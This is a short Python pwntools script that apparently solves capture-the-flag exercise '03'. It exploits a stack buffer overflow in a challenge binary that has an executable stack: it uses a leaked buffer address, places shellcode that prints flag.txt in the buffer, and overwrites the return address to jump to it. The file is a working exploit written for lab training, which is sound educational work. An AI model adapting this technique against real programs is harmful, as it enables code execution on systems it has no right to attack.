"""03 Shellcode: executable stack + leaked buffer address -> put shellcode in buf and return to it."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import asm, shellcraft, p64

elf, path, _ = chall("03")
show("protections", protections(elf))
off = buffer_offset(path)
show("offset to return address", off)
_, io = start("03")
io.recvuntil(b"Buffer is at ")
buf = int(io.recvline().strip(), 16)
show("leaked buffer address", hex(buf))
step("Shellcode: open/read/write flag.txt to stdout (no shell needed), then exit")
sc = asm(shellcraft.cat("flag.txt") + shellcraft.exit(0))
show("shellcode length", len(sc))
payload = sc.ljust(off, b"\x90") + p64(buf)
io.sendafter(b"payload: ", payload)
out = io.recvall(timeout=3)
show("program output", out)
done(find_flag(out))
